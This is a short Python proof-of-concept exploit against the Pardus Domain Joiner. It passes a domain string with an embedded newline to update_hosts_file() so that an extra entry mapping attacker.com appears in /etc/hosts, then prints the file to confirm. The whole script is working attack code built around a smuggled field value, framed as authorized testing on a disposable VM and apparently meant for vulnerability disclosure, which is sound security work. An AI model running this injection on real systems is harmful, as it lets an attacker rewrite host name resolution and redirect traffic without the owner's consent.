#!/usr/bin/env python3
# =============================================================
#  PoC: newline injection into /etc/hosts via the Domain Joiner
#  update_hosts_file() function.
#
#  FOR AUTHORIZED TESTING ONLY, on a disposable Pardus VM.
#  This modifies /etc/hosts (run as root) — snapshot first.
# =============================================================
import sys

sys.path.insert(0, "/usr/lib/python3/dist-packages")
from pardus_domain_joiner import config_manager

# Attacker-controlled values
comp_name = "evil"
domain = "example.com\n127.0.0.1 attacker.com"

config_manager.update_hosts_file(comp_name, domain)

print("---- /etc/hosts after injection ----")
with open("/etc/hosts", "r") as f:
    print(f.read())
# Expect an extra line:  127.0.0.1 attacker.com evil
